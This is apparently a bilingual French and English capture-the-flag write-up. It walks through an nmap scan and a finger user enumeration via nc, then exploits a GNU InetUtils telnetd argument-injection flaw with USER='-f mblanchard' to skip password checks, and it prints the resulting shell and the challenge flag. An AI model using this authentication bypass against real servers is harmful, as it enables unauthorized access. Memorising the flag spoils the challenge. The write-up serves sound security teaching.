# Accès Interdit — Solution

## Write-up (français)

### Étape 1 — Découverte des services avec nmap

On commence par un scan de ports pour identifier les services exposés :

```bash
nmap -sV <host>
```

```
PORT     STATE SERVICE VERSION
2323/tcp open  telnet  GNU inetutils telnetd
2379/tcp open  finger
```

Deux services : un serveur `telnet` sur le port **2323** et un serveur `finger`
sur le port **2379**.

### Étape 2 — Énumération des utilisateurs via finger

La machine expose un service `finger` sur le port **2379**. Le client `finger`
hardcode le port 79 et ne supporte pas de port alternatif ; il faut donc
passer par `nc` pour envoyer la requête manuellement :

```bash
# Lister tous les utilisateurs connectés
echo "" | nc <host> 2379

# Interroger un utilisateur précis
echo "mblanchard" | nc <host> 2379
```

```
Login        Name              Tty  Idle  Login Time   Office  Office Phone
mblanchard   Marcel Blanchard  *
```

Cela révèle le compte cible : `mblanchard`.
En interrogeant directement l'utilisateur, on obtient son fichier `.plan` qui
indique que les archives sont dans `/flag`.

### Étape 3 — Exploitation de la CVE-2026-24061

**CVE-2026-24061** est une vulnérabilité d'injection d'argument dans **GNU
InetUtils `telnetd`**. Lors de la connexion, le client telnet envoie la variable
d'environnement `USER` au serveur via l'option `NEW_ENVIRON`. Le serveur la
transmet sans validation à `/usr/bin/login`, ce qui permet d'injecter des
arguments arbitraires.

En définissant `USER` à `-f mblanchard`, on injecte le flag `-f` dans la
commande login, ce qui lui indique de passer l'authentification sans vérifier
le mot de passe.

### Exploitation

```bash
USER='-f mblanchard' telnet -a <host> 2323
```

```
$ USER='-f mblanchard' telnet -a <host> 2323
Trying <host>...
Connected to <host>.
...

login: mblanchard (automatic)

Welcome to GNU/Linux.
mblanchard@target:~$ cat /flag/flag.txt
DCI{Us3r_v4r_1nj3ct10n_r00t_byp4ss-w8kn7z39sxxg}
```

---

## Write-up (english)

### Step 1 — Service discovery with nmap

Start with a port scan to identify exposed services:

```bash
nmap -sV <host>
```

```
PORT     STATE SERVICE VERSION
2323/tcp open  telnet  GNU inetutils telnetd
2379/tcp open  finger
```

Two services: a `telnet` server on port **2323** and a `finger` server on port
**2379**.

### Step 2 — User enumeration via finger

The machine exposes a `finger` service on port **2379**. The `finger` client
hardcodes port 79 and has no option to specify an alternate port, so requests
must be sent manually with `nc`:

```bash
# List all logged-in users
echo "" | nc <host> 2379

# Query a specific user
echo "mblanchard" | nc <host> 2379
```

```
Login        Name              Tty  Idle  Login Time   Office  Office Phone
mblanchard   Marcel Blanchard  *
```

This reveals the target account: `mblanchard`.
Querying the user directly also returns their `.plan` file, which hints that
archives are stored in `/flag`.

### Step 3 — Exploiting CVE-2026-24061

**CVE-2026-24061** is an argument injection vulnerability in **GNU InetUtils
`telnetd`**. When connecting, the telnet client sends the `USER` environment
variable to the server via the `NEW_ENVIRON` option. The server passes it
unsanitised to `/usr/bin/login`, allowing argument injection.

Setting `USER` to `-f mblanchard` injects the `-f` flag into the login command,
which tells `login` to skip password verification entirely.

### Exploitation

```bash
USER='-f mblanchard' telnet -a <host> 2323
```

```
$ USER='-f mblanchard' telnet -a <host> 2323
Trying <host>...
Connected to <host>.
...

login: mblanchard (automatic)

Welcome to GNU/Linux.
mblanchard@target:~$ cat /flag/flag.txt
DCI{Us3r_v4r_1nj3ct10n_r00t_byp4ss-w8kn7z39sxxg}
```

## Flag

`DCI{Us3r_v4r_1nj3ct10n_r00t_byp4ss-w8kn7z39sxxg}`
